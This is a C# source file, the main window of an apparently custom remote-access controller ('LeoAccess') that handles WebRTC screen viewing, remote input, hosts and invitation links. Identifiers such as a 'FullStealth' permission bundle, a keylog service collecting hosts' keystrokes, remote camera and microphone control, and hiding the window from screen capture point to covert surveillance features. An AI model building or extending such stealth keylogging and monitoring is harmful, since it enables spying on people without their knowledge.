using System.IO;
using System.Net.Http;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.Json;
using System.Text.RegularExpressions;
using System.Windows;
using Microsoft.Web.WebView2.Core;
using System.Windows.Controls;
using System.Windows.Data;
using System.Windows.Input;
using System.Windows.Interop;
using System.Windows.Media;
using System.Windows.Media.Animation;
using System.Windows.Media.Imaging;
using System.Windows.Threading;
using Microsoft.AspNetCore.SignalR.Client;
using LeoAccess.Contracts.Authentication;
using LeoAccess.Contracts.Credits;
using LeoAccess.Contracts.Devices;
using LeoAccess.Contracts.Diagnostics;
using LeoAccess.Contracts.EmailNotifications;
using LeoAccess.Contracts.Input;
using LeoAccess.Contracts.Notifications;
using LeoAccess.Contracts.Permissions;
using LeoAccess.Contracts.Sessions;
using LeoAccess.Contracts.Signalling;
using LeoAccess.Contracts.Updates;
using LeoAccess.Controller.Dialogs;
using LeoAccess.Controller.Controls;
using LeoAccess.Controller.Rendering;
using LeoAccess.Controller.Services;
using LeoAccess.Controller.ViewModels;
using LeoAccess.Media;
using LeoAccess.Media.Input;
using LeoAccess.Media.WebRtc;
using LeoAccess.Security;
using LeoAccess.Windows;

namespace LeoAccess.Controller;

public partial class MainWindow : Window
{
    private readonly ControllerConfigStore _configStore;
    private readonly SessionClient _sessionClient;
    private readonly IClipboardService _clipboardService;
    private readonly IConfirmationService _confirmationService;
    private readonly IStepUpAuthPrompt _stepUpPrompt;
    private readonly ControllerAdminViewModel _adminVm;
    private readonly RemoteVideoRenderer _videoRenderer;

    private Guid? _activeSessionId;
    private Guid? _selectedUserId;
    private int _selectedUserIndex = -1;
    private DataGrid? _activeSelectionGrid;
    private ListBox? _activeSelectionList;
    private int _userSelectionVersion;
    private bool _suppressUserSelectionPrompt;
    private Guid? _selectedDeviceId;
    private int _selectedDeviceIndex = -1;
    private string? _selectedInvitationKey;
    private int _selectedInvitationIndex = -1;
    private string? _selectedInvitationLinkKey;
    private int _selectedInvitationLinkIndex = -1;
    private string? _selectedNotificationKey;
    private int _selectedNotificationIndex = -1;
    private string? _selectedOverviewInvitationKey;
    private int _selectedOverviewInvitationIndex = -1;
    private Guid? _hostEditorDeviceId;
    private Guid? _accountEditorUserId;
    private DeviceDto? _activeRemoteHost;
    private bool _hasRenderedWebRtcFrame;
    private bool _hostLockedDuringConnect;
    private bool _hostConfirmedLocked;
    private string? _hostLockedDetail;
    private DateTime _lastWebRtcFrameUtc = DateTime.MinValue;
    private DateTime _lastRenderedFrameUtc = DateTime.MinValue;
    private DateTime _lastFrameUiDispatchUtc = DateTime.MinValue;
    private bool _previewFallbackActive;
    private DateTime _videoResumeSinceUtc = DateTime.MinValue;
    private string _lastBannerKey = string.Empty;
    private long _pendingMoveSeq;
    private double _pendingMoveX;
    private double _pendingMoveY;
    private long _lastMoveSentSeq;
    private int _movesInFlight;
    private DevicePermission _invitePermissionBaseCeiling = DevicePermissionBundles.FullStealth;
    private DevicePermission _invitePermissionCeiling = DevicePermissionBundles.FullStealth;
    private bool _hudVisible;
    private bool _remoteControlActive;
    private bool _loopbackSession;
    private bool _loopbackAudioPlaybackMuted;
    private bool _loopbackAudioUserOverride;
    private ControlMode _preferredControlMode = ControlMode.Shared;
    private bool _preferredPrivacyScreenEnabled;
    private ControlMode _controlMode = ControlMode.Shared;
    private bool _privacyScreenEnabled;
    private bool _autoInputPointerInside;
    private bool _autoInputBlocked;
    private Task? _autoInputStartTask;
    private bool _suppressControlModeUi;
    private readonly SemaphoreSlim _controlTransitionLock = new(1, 1);
    private readonly object _controlPolicySync = new();
    private readonly HashSet<RemoteMouseButton> _activePressedMouseButtons = [];
    private CancellationTokenSource? _controlPolicyWaitCts;
    private DispatcherTimer? _moveFlushTimer;
    private bool _releasingViewportCapture;
    private long _controlStateEpoch;
    private TaskCompletionSource<ControlPolicyStateDto>? _pendingControlPolicy;
    private Guid _pendingPolicySession;
    private ControlMode _pendingPolicyMode;
    private bool _pendingPolicyPrivacy;
    private bool _pendingPolicyActive;
    private string _exitFullScreenShortcut = "Esc";
    private string _privacyModeShortcut = "Alt+P";
    private string _audioToggleShortcut = "Alt+A";
    private string _microphoneToggleShortcut = "Alt+V";
    private string _cameraToggleShortcut = "Alt+C";
    private string _disconnectShortcut = "Alt+D";
    private bool _suppressShortcutDirty;
    private bool _securityPromptNoticeActive;
    private CancellationTokenSource? _inputHeartbeatCts;
    private RemoteShortcutMonitor? _shortcutMonitor;
    private int _controlHeartbeatFailures;
    private bool _controlModeChanging;
    private bool _explicitPolicyTransitionInFlight;
    private long _pendingPolicySequence;
    private bool _hostConnectionBusy;
    private readonly SemaphoreSlim _connectGate = new(1, 1);
    private byte[]? _inviteDocumentUploadBytes;
    private string? _inviteDocumentUploadName;
    private bool _remoteAudioEnabled = true;
    private int _remoteVideoWidth = 1280;
    private int _remoteVideoHeight = 720;
    private bool _remoteVideoSurfaceInitialized;
    private HostCursorPositionDto? _lastHostCursor;
    private bool _hostUnavailable;
    private long _hostUnavailableFrameCount;
    private string _hostCursorDiagnostic = "none";
    private string _activeHostDisplayName = "Remote computer";
    private AppThemeMode _currentTheme = AppThemeMode.Light;
    private ReleaseManifestDto? _pendingUpdateManifest;
    private bool _startupUpdateCheckDone;
    private long _lastMouseMoveSentTicks;
    private readonly HashSet<int> _textInputKeys = [];
    private RemoteInputDiagnosticsDto? _lastInputDiag;
    private CaptureDiagnosticsDto? _lastCaptureDiag;
    private Microsoft.Win32.SessionSwitchEventHandler? _sessionSwitchHandler;
    private bool _isClosing;
    private bool _closeCompleted;
    private RemoteOverlayWindow? _remoteFloatingWindow;
    private Point _overlayToolbarOffset;
    private RemoteOverlayWindow? _remoteFullScreenWindow;
    private CameraWindow? _activeCameraWindow;
    private Task? _activeCameraCleanupTask;
    private bool _openingCameraWindow;
    private bool _testRemoteControlSetupActive;
    private bool _serverSettingsPageOpen;
    private bool _serverMigrationPageOpen;
    private readonly LoopbackTestHostManager _testHostManager;
    private readonly LocalFileProtection _fileProtection = new();
    private readonly LocalGalleryService _galleryService;
    private readonly InjectedInputMonitor _injectedInput = new();
    private bool _isPasswordVisible;
    private bool _isAuthRegPasswordVisible;
    private bool _isAuthRegConfirmPasswordVisible;
    private DispatcherTimer? _usernameCheckTimer;
    private DispatcherTimer? _registrationPollTimer;
    private bool _emailDesignerReady;
    private Task? _emailDesignerInitTask;
    private readonly TaskCompletionSource<bool> _emailDesignerReadySignal = new(TaskCreationOptions.RunContinuationsAsynchronously);
    private string? _emailDesignerLoadedTemplateKey;
    private bool _emailDesignerLoadingTemplate;
    private int _emailDesignerDesignLoadCount;

    internal int EmailDesignerDesignLoadCount => _emailDesignerDesignLoadCount;
    private DispatcherTimer? _resendCountdownTimer;
    private DateTimeOffset _resendAvailableAtUtc = DateTimeOffset.MinValue;
    private string? _registrationTrackingToken;
    private string _registrationRequestId = Guid.NewGuid().ToString("N");
    private string? _pendingDeepLinkTarget;
    private string _registrationEmail = string.Empty;
    private int _registrationPollFailures;
    private DispatcherTimer? _emailChangePollTimer;
    private bool _handlingSessionInvalidation;
    private bool _signInInProgress;
    private Guid? _selectedInvitationId;
    private bool _suppressInvitationLinkFill;
    private InvitationLinkKind _selectedInvitationKind = InvitationLinkKind.Document;
    private InvitationLinkKind _createInvitationKind = InvitationLinkKind.Document;
    private string? _autoMeetingLinkName;
    private Task? _invitePreviewInitTask;
    private bool _invitePreviewReady;
    private string? _invitePreviewDocumentPath;
    private Guid? _invitePreviewLoadedId;
    private Guid? _invitePreviewLoadingId;
    private int _invitePreviewLoadVersion;
    private int _invitePreviewNavigationVersion;
    private Guid? _invitationEditorLoadedId;
    private int _invitationEditorLoadVersion;
    private string? _pendingFundingIdempotencyKey;
    private DispatcherTimer? _activityToastTimer;
    private DispatcherTimer? _activationKeyHideTimer;
    private DispatcherTimer? _activationKeyCopiedTimer;
    private DispatcherTimer? _copyFeedbackTimer;
    private Button? _copyFeedbackButton;
    private object? _copyFeedbackOriginalContent;
    private Style? _copyFeedbackOriginalStyle;
    private DevicePermission _invitationPermissionSnapshot;
    private string _invitationNameSnapshot = string.Empty;
    private string _invitationExpirySnapshot = string.Empty;
    private bool _suppressInvitationPermissionUi;
    private bool _selectedInvitationIsConnection;
    private string _administratorContactEmailSnapshot = string.Empty;
    private string _administratorContactWhatsAppSnapshot = string.Empty;
    private string? _lastSuccessfulServerTestUrl;
    private bool _updateCheckInProgress;
    private bool _updateApplyInProgress;
    private readonly AsyncOperationGuard _connectGuard = new();
    private readonly AsyncOperationGuard _hostActionGuard = new();
    private readonly AsyncOperationGuard _invitationMutationGuard = new();
    private readonly AsyncOperationGuard _invitationCreateGuard = new();
    private readonly AsyncOperationGuard _storageCleanupGuard = new();
    private DispatcherTimer? _updateStatusClearTimer;
    private DispatcherTimer? _updatePollTimer;
    private string? _availableBannerVersion;
    private readonly HashSet<string> _recordedUpdateNotificationVersions = new(StringComparer.OrdinalIgnoreCase);
    private bool _refreshingGallery;
    private string? _galleryHostFilter;
    private System.ComponentModel.ICollectionView? _remoteHostSelectorView;
    private Guid? _lastRemoteHostSelectionId;
    private bool _remoteHostSyncQueued;
    private static readonly Guid TestRemoteControlOptionId = new("7A11E57E-7E57-4A11-9E57-7E57A11E57E0");
    private readonly System.Collections.ObjectModel.ObservableCollection<DeviceDto> _remoteHostChoices = new();
    private Guid? _galleryHostFilterId;
    private string? _keylogHostFilter;
    private Guid? _keylogHostFilterId;
    private readonly LocalKeylogService _localKeylogs;
    private readonly HostIdentityRegistry _hostIdentities;
    private readonly HashSet<string> _mergedHostPairs = new(StringComparer.OrdinalIgnoreCase);
    private DispatcherTimer? _keylogRefreshTimer;
    private bool _loadingKeylogs;
    private DispatcherTimer? _globalErrorToastTimer;
    private DispatcherTimer? _profileStatusToastTimer;
    private string? _emailConfigSnapshot;
    private readonly Stack<AdminNavSection> _navigationHistory = new();
    private DispatcherTimer? _liveStatusTimer;
    private CancellationTokenSource? _diagnosticsPollCts;
    private Guid? _activeDiagnosticsRunId;
    private DiagnosticRunDto? _latestDiagnosticsRun;
    private ControllerDiagnosticReportBundle? _latestDiagnosticsBundle;
    private bool _localDiagnosticsRunning;
    private string? _lastActivityToastText;
    private string? _lastGlobalErrorToastText;
    private readonly Dictionary<System.Windows.Controls.TextBlock, DispatcherTimer> _inlineFeedbackTimers = new();

    internal TimeSpan SuccessToastDuration { get; set; } = TimeSpan.FromSeconds(4);
    internal TimeSpan ErrorToastDuration { get; set; } = TimeSpan.FromSeconds(6);

    public MainWindow()
        : this(
            sessionClient: null,
            configStore: null,
            clipboardService: null,
            confirmationService: null,
            stepUpAuthPrompt: null)
    {
    }

    internal MainWindow(
        SessionClient? sessionClient,
        ControllerConfigStore? configStore,
        IClipboardService? clipboardService,
        IConfirmationService? confirmationService,
        IStepUpAuthPrompt? stepUpAuthPrompt)
    {
        _galleryService = new LocalGalleryService(fileProtection: _fileProtection);
        _localKeylogs = new LocalKeylogService(_fileProtection);
        _hostIdentities = new HostIdentityRegistry();
        InitializeComponent();
        CaptureExclusion.Exclude(this);
        KeyboardNavigation.SetTabNavigation(ViewportBorder, KeyboardNavigationMode.None);
        KeyboardNavigation.SetDirectionalNavigation(ViewportBorder, KeyboardNavigationMode.None);
        ViewportBorder.LostMouseCapture += ViewportBorder_LostMouseCapture;
        AttachShortcutCardDragSwap();

        AddHandler(UIElement.PreviewMouseDownEvent, new MouseButtonEventHandler(OnGlobalPreviewMouseDownForActivationKey), true);

        _configStore = configStore ?? new ControllerConfigStore();
        InitializePersistedUpdateState();
        _sessionClient = sessionClient ?? new SessionClient(_configStore);
        _clipboardService = clipboardService ?? new WpfClipboardService();
        _confirmationService = confirmationService ?? new WpfConfirmationService();
        _stepUpPrompt = stepUpAuthPrompt ?? new WpfStepUpAuthPrompt(() => this);
        var initialConfig = _configStore.Load();
        _preferredControlMode = Enum.IsDefined(initialConfig.LastControlMode)
            ? initialConfig.LastControlMode
            : ControlMode.Shared;
        _preferredPrivacyScreenEnabled = initialConfig.LastPrivacyScreenEnabled;
        _controlMode = _preferredControlMode;
        _privacyScreenEnabled = false;
        _shortcutMonitor = new RemoteShortcutMonitor(initialConfig.ControlModeShortcut);
        _shortcutMonitor.UpdateDisconnectShortcut(initialConfig.DisconnectShortcut);
        AddHandler(
            Keyboard.GotKeyboardFocusEvent,
            new KeyboardFocusChangedEventHandler(OnGlobalShortcutFocusChanged),
            handledEventsToo: true);
        AddHandler(
            TextBox.TextChangedEvent,
            new TextChangedEventHandler(OnShortcutTextChanged),
            handledEventsToo: true);
        _shortcutMonitor.ToggleModeRequested += () => BeginUi(() => _ = ToggleControlModeAsync(fromShortcut: true));
        _shortcutMonitor.EmergencyReleaseRequested += HandleEmergencyReleaseOffUi;
        _shortcutMonitor.DisconnectRequested += () =>
            BeginUi(() => _ = DisconnectActiveSessionAsync());
        _shortcutMonitor.PrivacyToggleRequested += () =>
            BeginUi(() => _ = ApplyPrivacyAsync(!_privacyScreenEnabled));
        _shortcutMonitor.AudioToggleRequested += () =>
            BeginUi(() => _ = ToggleRemoteAudioAsync());
        _shortcutMonitor.MicrophoneToggleRequested += () =>
            BeginUi(() => _ = ToggleRemoteMicrophoneAsync());
        _shortcutMonitor.CameraToggleRequested += () =>
            BeginUi(() => _ = ToggleRemoteCameraAsync());
        _shortcutMonitor.RemoteKeyCaptured += (vk, down) =>
            BeginUi(() => _ = SendOverlayKeyAsync(KeyInterop.KeyFromVirtualKey(vk), down));
        _adminVm = new ControllerAdminViewModel(_sessionClient, _clipboardService, _confirmationService, _stepUpPrompt, BeginUi);
        try
        {
            _adminVm.LocalMachineHardwareId = WindowsAclSecurity.GetHashedMachineHardwareId();
        }
        catch
        {
            // The dashboard falls back to counting every approved Host if the local
            // hardware identity cannot be read.
        }
        _adminVm.HostBecameAvailable += name =>
        {
            ControllerSounds.Play(ControllerSound.ComputerAvailable);
            SetActivityStatus($"{name} is now available.");
        };
        _adminVm.DevicesRefreshed += () => BeginUi(() =>
        {
            RestoreDeviceSelection();
            SynchronizeRemoteHostChoices();
            ApplyActiveHostLockState();
        });
        _adminVm.DeviceDeleted += deviceId => BeginUi(() => HandleDeletedHostCaches(deviceId));
        _adminVm.DeviceNameChanged += (deviceId, oldName, newName) =>
            BeginUi(() => HandleDeviceNameChanged(deviceId, oldName, newName));

        _videoRenderer = new RemoteVideoRenderer(
            RemoteVideoImage,
            onFrameRendered: (sessionId, frameSequence, width, height) =>
            {
                var firstRenderedFrame = !_hasRenderedWebRtcFrame;
                _hasRenderedWebRtcFrame = true;
                _lastWebRtcFrameUtc = DateTime.UtcNow;
                _sessionClient.NotifyWebRtcFrameRendered(sessionId, frameSequence, width, height);
                if (firstRenderedFrame && _activeSessionId == sessionId)
                {
                    UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromPhase(
                        FriendlyConnectionState.Connected, _activeHostDisplayName));
                    UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
                    ControllerSounds.Play(ControllerSound.HostConnected);
                }
            },
            onFrameDropped: sessionId => _sessionClient.RecordWebRtcPreRenderDrop(sessionId));
        _videoRenderer.BitmapChanged += bitmap =>
        {
            if (bitmap is null || bitmap.PixelWidth <= 0 || bitmap.PixelHeight <= 0)
                return;

            var width = bitmap.PixelWidth;
            var height = bitmap.PixelHeight;
            if (width == _remoteVideoWidth
                && height == _remoteVideoHeight
                && _remoteVideoSurfaceInitialized)
            {
                return;
            }

            BeginUi(() =>
            {
                _remoteVideoWidth = width;
                _remoteVideoHeight = height;
                // Lock the rendered surface to the first frame's aspect ratio. WebRTC can
                // change the encoded resolution mid-session; without this the Uniform image
                // visibly zooms in and out whenever the stream resolution changes.
                if (double.IsNaN(RemoteVideoSurface.Width) || RemoteVideoSurface.Width <= 0)
                {
                    RemoteVideoSurface.Width = width;
                    RemoteVideoSurface.Height = height;
                }
                _remoteVideoSurfaceInitialized = true;
                RepositionHostCursor();
            });
        };

        _testHostManager = new LoopbackTestHostManager(
            _sessionClient,
            () => _shortcutMonitor?.CurrentShortcut ?? ControlShortcutParser.DefaultControlShortcut);
        _testHostManager.StatusChanged += status => BeginUi(() =>
        {
            SettingsTestComputerStatusText.Text = status;
            if (_testRemoteControlSetupActive)
                ShowTopNotification(status, TopNotificationKind.Info, autoDismiss: false);
        });
        SettingsTestComputerNameText.Text = _testHostManager.TestComputerName;

        _sessionSwitchHandler = (_, args) =>
        {
            if (args.Reason is Microsoft.Win32.SessionSwitchReason.SessionLock
                or Microsoft.Win32.SessionSwitchReason.ConsoleDisconnect
                or Microsoft.Win32.SessionSwitchReason.RemoteDisconnect)
            {
                _fileProtection.LockAll();
            }
        };
        Microsoft.Win32.SystemEvents.SessionSwitch += _sessionSwitchHandler;

        InitializeUiBindings();
        WireSessionClientEvents();
        Loaded += (_, _) =>
        {
            _ = RefreshTestComputerStatusAsync();
            PopulateRememberedCredentials();
            _ = TryRestoreRememberedSessionAsync();
        };
        StateChanged += MainWindow_StateChanged;

        Deactivated += (_, _) =>
        {
            // Keep remote input alive while the detached viewer is the active window.
            if (_remoteFloatingWindow is { IsVisible: true } || _remoteFullScreenWindow is { IsVisible: true })
                return;
            ReleaseViewportMouseCapture();
            _autoInputPointerInside = false;
            _autoInputBlocked = false;
            // Exclusive Control is an explicit lock; losing focus must not silently downgrade it.
            if (_controlMode != ControlMode.Exclusive
                && !_explicitPolicyTransitionInFlight
                && !_controlModeChanging)
                _ = StopRemoteControlAsync(sendReleaseAll: true, "LEO ACCESS window lost focus", silent: true);
        };
        Activated += async (_, _) =>
        {
            if (_controlMode == ControlMode.ViewOnly || _activeSessionId is null)
                return;
            // A transient auto-input failure or an away period must not wedge input forever.
            _autoInputBlocked = false;
            if (!_remoteControlActive
                && RemoteVideoImage?.IsMouseOver == true
                && _controlMode != ControlMode.ViewOnly)
            {
                await EnsureAutoRemoteInputActiveAsync();
            }
        };
        Closing += MainWindow_Closing;

        _liveStatusTimer = new DispatcherTimer(DispatcherPriority.Background, Dispatcher)
        {
            Interval = TimeSpan.FromSeconds(15)
        };
        _liveStatusTimer.Tick += async (_, _) =>
        {
            if (_isClosing || !_sessionClient.IsSignedIn)
                return;
            try
            {
                await _adminVm.RefreshLiveStatusAsync();
                if (!_adminVm.IsAdmin)
                    await _adminVm.RefreshDevicesOnlyAsync();
                if (_adminVm.CanManageInvitations)
                    await _adminVm.RefreshInvitationsAsync();

                if (_sessionClient.SignedInIsPrimaryAdministrator)
                    await RefreshStorageDashboardAsync(forceRefresh: false);

                if (UsersView.Visibility == Visibility.Visible
                    && UsersList.SelectedItem is UserDto selectedUser)
                {
                    try
                    {
                        var detail = await _adminVm.LoadControllerAccountDetailsAsync(selectedUser.Id);
                        ApplyAccountPresence(detail.IsOnline, detail.LastOnlineAt);
                    }
                    catch
                    {
                        // Presence refresh is best-effort.
                    }
                }

                RefreshSelectedDeviceDetails();
                _ = RefreshActiveHostLockStateAsync();
            }
            catch
            {
                // Evaluator already captures probe errors cleanly.
            }
        };
        _liveStatusTimer.Start();
    }

    internal ControllerAdminViewModel AdminViewModel => _adminVm;

    private void InitializeUiBindings()
    {
        var cfg = _configStore.Load();
        BackendUrlBox.Text = cfg.BackendBaseUrl ?? string.Empty;
        if (ServerUrlSettingsBox is not null)
            ServerUrlSettingsBox.Text = cfg.BackendBaseUrl ?? string.Empty;
        if (RememberMeCheckBox is not null)
            RememberMeCheckBox.IsChecked = cfg.RememberMeEnabled;
        if (!string.IsNullOrWhiteSpace(cfg.RememberedEmail) && string.IsNullOrWhiteSpace(EmailBox.Text))
            EmailBox.Text = cfg.RememberedEmail;
        ConfigStatusText.Text = "Sign in to continue.";

        _currentTheme = ThemeManager.ParseTheme(cfg.Theme);
        ThemeManager.ApplyTheme(_currentTheme, Resources);
        UpdateHeaderThemeVisual();

        var currentVer = GetCurrentAppVersion();
        UpdateCurrentVersionText.Text = $"Installed version: {currentVer}";
        UpdateFeedUrlBox.Text = cfg.UpdateManifestUrl;
        if (ControlModeShortcutBox is not null)
            ControlModeShortcutBox.Text = cfg.ControlModeShortcut;
        _exitFullScreenShortcut = cfg.ExitFullScreenShortcut;
        _privacyModeShortcut = cfg.PrivacyModeShortcut;
        _audioToggleShortcut = cfg.AudioToggleShortcut;
        _microphoneToggleShortcut = cfg.MicrophoneToggleShortcut;
        _cameraToggleShortcut = cfg.CameraToggleShortcut;
        _disconnectShortcut = cfg.DisconnectShortcut;
        if (DisconnectShortcutBox is not null)
            DisconnectShortcutBox.Text = _disconnectShortcut;
        if (ExitFullScreenShortcutBox is not null)
            ExitFullScreenShortcutBox.Text = _exitFullScreenShortcut;
        if (PrivacyModeShortcutBox is not null)
            PrivacyModeShortcutBox.Text = _privacyModeShortcut;
        if (AudioToggleShortcutBox is not null)
            AudioToggleShortcutBox.Text = _audioToggleShortcut;
        if (MicrophoneToggleShortcutBox is not null)
            MicrophoneToggleShortcutBox.Text = _microphoneToggleShortcut;
        if (CameraToggleShortcutBox is not null)
            CameraToggleShortcutBox.Text = _cameraToggleShortcut;
        ApplyShortcutCardOrder(cfg.ShortcutCardOrder);



        DiagnosticsHudPanel.Visibility = Visibility.Collapsed;
        ToggleHudButton.Content = "Diagnostics: Off";
        _preferredControlMode = Enum.IsDefined(cfg.LastControlMode) ? cfg.LastControlMode : ControlMode.Shared;
        _preferredPrivacyScreenEnabled = cfg.LastPrivacyScreenEnabled;
        _controlMode = _preferredControlMode;
        _privacyScreenEnabled = false;
        SetControlModeSelection(_controlMode);
        SetPrivacySelection(false);
        UpdateSessionControlButtons(isConnected: false, DevicePermission.None);
        UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromPhase(FriendlyConnectionState.Idle));
        HelpDiagnosticsOutputBox.Text = _adminVm.BuildRedactedDiagnosticsReport(currentVer);

        DevicesList.ItemsSource = _adminVm.FilteredDevices;
        _remoteHostSelectorView = CollectionViewSource.GetDefaultView(_adminVm.AllDevices);
        _remoteHostSelectorView.Filter = item => item is DeviceDto host
            && host.IsApproved
            && !host.IsRevoked;
        _adminVm.AllDevices.CollectionChanged += (_, _) => ScheduleSynchronizeRemoteHostChoices();
        RemoteScreenHostSelector.ItemsSource = _remoteHostChoices;
        SynchronizeRemoteHostChoices();
        OverviewOnlineDevicesList.ItemsSource = _adminVm.OnlineDevices;
        OverviewPendingList.ItemsSource = _adminVm.PendingApprovalDevices;
        HostDetailsScroll.Visibility = Visibility.Collapsed;
        HostDetailsEmptyHint.Visibility = Visibility.Visible;
        InvitationLinksGrid.ItemsSource = _adminVm.InvitationLinks;
        InvitationLinksGrid.AddHandler(
            ScrollViewer.RequestBringIntoViewEvent,
            new RequestBringIntoViewEventHandler((_, args) => args.Handled = true),
            handledEventsToo: true);
        UsersList.ItemsSource = _adminVm.FilteredUsers;
        OverviewInvitationsList.ItemsSource = _adminVm.OverviewRecentInvitations;
        SelectedUserHostsList.ItemsSource = _adminVm.SelectedAccountHosts;
        NotificationsList.ItemsSource = _adminVm.NotificationsView;
        AdminFundingAuditGrid.ItemsSource = _adminVm.AdminFundingAuditRows;
        AccountPermissionEditor.ClearTarget("Select an account from the Accounts list to manage global permissions.");
        HostPermissionEditor.ClearTarget("Select a Host from the Host Devices list to manage its permissions.");
        AccountPermissionEditor.SaveRequested += AccountPermissionEditor_SaveRequested;
        HostPermissionEditor.SaveRequested += HostPermissionEditor_SaveRequested;

        EvaluatePortableInstallPrompt();

        _adminVm.PropertyChanged += (_, _) => BeginUi(SyncChromeFromViewModel);
        SyncChromeFromViewModel();
        NavigateToSection(AdminNavSection.Overview);
    }

    private void WireSessionClientEvents()
    {
        _sessionClient.StatusMessage += msg => BeginUi(() =>
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(msg)));
        _sessionClient.NotificationCreated += notification => BeginUi(() =>
        {
            SetActivityStatus($"Notification: {notification.Title}");
        });
        _sessionClient.KeylogUpdated += deviceId => BeginUi(() =>
        {
            // A Host that was offline uploads its durable spool as soon as it reconnects.
            // Refresh the open Key-Log view without waiting for the periodic poll.
            if (FilesView?.Visibility == Visibility.Visible
                && KeylogsSectionPanel?.Visibility == Visibility.Visible)
            {
                _ = LoadKeylogsAsync();
            }
        });
        _sessionClient.DeviceUpdated += dev => BeginUi(() =>
        {
            if (_activeRemoteHost is not null && dev.Id == _activeRemoteHost.Id)
            {
                var previous = _activeRemoteHost;
                _activeRemoteHost = dev with
                {
                    EffectivePermissions = dev.EffectivePermissions == DevicePermission.None
                        ? previous.EffectivePermissions
                        : dev.EffectivePermissions,
                    ObservedPublicIp = string.IsNullOrWhiteSpace(dev.ObservedPublicIp)
                        ? previous.ObservedPublicIp
                        : dev.ObservedPublicIp,
                    ReportedPrivateIp = string.IsNullOrWhiteSpace(dev.ReportedPrivateIp)
                        ? previous.ReportedPrivateIp
                        : dev.ReportedPrivateIp
                };
                ConnectionHostIpText.Text = $"Host IP: {HostAddressForDisplay(_activeRemoteHost.ObservedPublicIp, _activeRemoteHost.ReportedPrivateIp, _activeRemoteHost)}";
                if (!dev.IsCurrentlyOnline || dev.HostState == HostState.Hibernating)
                    UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.ForSelectedHost(dev));
                // The device record is the authoritative WTS lock state. Negotiation
                // phases can report HostUnlocked before Windows has actually switched
                // desktops, so never clear the badge from a phase alone.
                SetHostLockedUi(dev.IsInteractiveSessionLocked);
                UpdateSessionControlButtons(_activeSessionId is not null, _sessionClient.ActiveSessionPermissions);
            }
        });
        _sessionClient.SessionInvalidated += msg => BeginUi(() => _ = HandleSessionInvalidatedAsync(msg));
        _sessionClient.WebRtcFrameDecoded += OnWebRtcFrameDecoded;
        _sessionClient.RemoteMicrophoneStateChanged += enabled => BeginUi(() => UpdateMicrophoneButton(enabled));
        _sessionClient.RemoteAudioStateChanged += enabled => BeginUi(() =>
        {
            _remoteAudioEnabled = enabled;
            UpdateSessionControlButtons(_activeSessionId is not null, _sessionClient.ActiveSessionPermissions);
        });
        _sessionClient.CameraRevoked += (sessionId, reason) => BeginUi(() =>
        {
            if (_activeSessionId == sessionId || _activeSessionId is null)
            {
                _activeCameraWindow?.Close();
                _activeCameraWindow = null;
                UpdateCameraButtonState();
                SetActivityStatus($"Camera access revoked: {UserFriendlyErrorMapper.ToFriendlyMessage(reason)}");
            }
        });
        _sessionClient.WebRtcDiagnosticsUpdated += snapshot => BeginUi(() =>
        {
            UpdateDiagnosticsHud(snapshot);
            UpdateActiveSessionIndicator();
        });
        _sessionClient.WebRtcNegotiationStateReceived += state => BeginUi(() =>
        {
            if (state.SessionId != _activeSessionId)
                return;
            if (ConnectionStatusTranslator.IsHostLockedNegotiationState(state))
            {
                _hostLockedDuringConnect = true;
                _hostLockedDetail = state.Detail;
                _ = RefreshActiveHostLockStateAsync();
            }
            else if (string.Equals(state.Phase, "HostUnlocked", StringComparison.OrdinalIgnoreCase))
            {
                _hostLockedDuringConnect = false;
                _hostLockedDetail = null;
                // Confirm against the Host's WTS lock state; the phase alone is a
                // hint and must not make the badge flicker off while still locked.
                _ = RefreshActiveHostLockStateAsync();
            }

            var lostMedia = DateTime.UtcNow - _lastWebRtcFrameUtc > TimeSpan.FromSeconds(2);
            if (state.Phase is "Failed" or "Disconnected"
                || (state.Phase is "Connecting" or "Reconnecting" && lostMedia))
            {
                // A re-established connection must trigger the connected sound and first-frame UI
                // refresh again, and the banner must be allowed to re-render.
                _hasRenderedWebRtcFrame = false;
                _lastBannerKey = string.Empty;
            }
        });
        _sessionClient.HostCursorReceived += cursor => BeginUi(() => ApplyHostCursor(cursor));
        _sessionClient.CaptureDiagnosticsReceived += diag => BeginUi(() =>
        {
            _lastCaptureDiag = diag;
            UpdateSecurityPromptNotice(diag);
            if (!_hasRenderedWebRtcFrame
                && _sessionClient.ActiveSessionId is Guid activeId
                && diag.SessionId == activeId
                && diag.SessionId == _activeSessionId)
            {
                PreviewMetaText.Text = string.Empty;
            }
        });
        _sessionClient.ControlPolicyStateReceived += policy => BeginUi(() => OnControlPolicyStateReceived(policy));
        _sessionClient.SessionChannelRejoined += sessionId => BeginUi(() => _ = OnSessionChannelRejoinedAsync(sessionId));
        _sessionClient.HubStateChanged += state => BeginUi(() => OnHubStateChanged(state));
        _sessionClient.RemoteInputDiagnosticsReceived += diag => BeginUi(() => _lastInputDiag = diag);

        _sessionClient.RecoveryProgressChanged += progress => BeginUi(() =>
        {
            if (_activeSessionId is Guid activeId && progress.SessionId != Guid.Empty && progress.SessionId != activeId)
                return;

            var translated = ConnectionStatusTranslator.FromRecoveryProgress(progress, _activeHostDisplayName);
            var recentFrame = _lastRenderedFrameUtc != DateTime.MinValue
                && DateTime.UtcNow - _lastRenderedFrameUtc < TimeSpan.FromSeconds(3);
            var hostSleeping = translated.State is
                FriendlyConnectionState.HostSleeping or
                FriendlyConnectionState.WaitingForWindowsResume;
            // A recent frame must not mask an explicit sleep/unreachable event: the Host can
            // go to sleep while the peer connection still reports connected.
            if (!hostSleeping
                && recentFrame
                && (_sessionClient.ActiveWebRtcSession is { IsPeerConnected: true } || _previewFallbackActive))
            {
                translated = ConnectionStatusTranslator.FromPhase(
                    FriendlyConnectionState.Connected,
                    _activeHostDisplayName);
            }
            UpdateFriendlyConnectionBanner(translated);
            if (_activeSessionId is not null)
            {
                IceRestartButton.IsEnabled = progress.CanRetryNow || progress.State == SessionRecoveryState.SessionActive;
                IceRestartButton.Content = progress.CanRetryNow ? "Retry Now" : "Reconnect";
            }
        });

        _sessionClient.SessionEnded += reason => BeginUi(() =>
        {
            _remoteControlActive = false;
            _autoInputPointerInside = false;
            _autoInputStartTask = null;
            _autoInputBlocked = false;
            Interlocked.Increment(ref _controlStateEpoch);
            CancelControlPolicyWait();
